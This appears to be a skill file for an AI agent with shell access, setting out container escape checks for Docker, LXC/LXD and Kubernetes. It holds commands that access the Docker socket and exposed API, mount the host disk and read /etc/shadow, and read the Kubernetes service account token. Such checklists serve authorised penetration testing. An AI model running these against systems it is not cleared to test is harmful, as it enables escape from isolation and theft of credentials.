---
name: bb-container
description: |
  Container escape analysis for Docker, LXC/LXD, and Kubernetes environments.
  Identifies container escape vectors when inside a containerized environment.
argument-hint: "[--docker] [--lxc] [--k8s]"
allowed-tools:
  - Bash
  - Read
  - Write
  - TodoWrite
---

# Container Escape Analysis

## Detection
```bash
# Am I in a container?
cat /proc/1/cgroup 2>/dev/null | grep -i docker
ls /.dockerenv 2>/dev/null
cat /proc/1/cgroup 2>/dev/null | grep -i lxc
hostname  # Random hex = likely container
```

## Docker Escape Vectors

### Docker Socket
```bash
ls -la /var/run/docker.sock
# If accessible:
curl -s --unix-socket /var/run/docker.sock http://localhost/images/json
```

### Privileged Container
```bash
fdisk -l  # If can see host disks
mount /dev/sda1 /mnt
cat /mnt/etc/shadow
```

### Docker API Exposed
```bash
curl -s http://172.17.0.1:2375/version
curl -s http://host.docker.internal:2375/version
```

### Capabilities
```bash
cat /proc/1/status | grep -i cap
capsh --print
```

## LXC/LXD Escape
```bash
id  # Check for lxd group
# If in lxd group: mount host filesystem
```

## Kubernetes
```bash
# Check for service account token
cat /var/run/secrets/kubernetes.io/serviceaccount/token
# Check API access
curl -sk https://kubernetes.default.svc/api/v1/
```
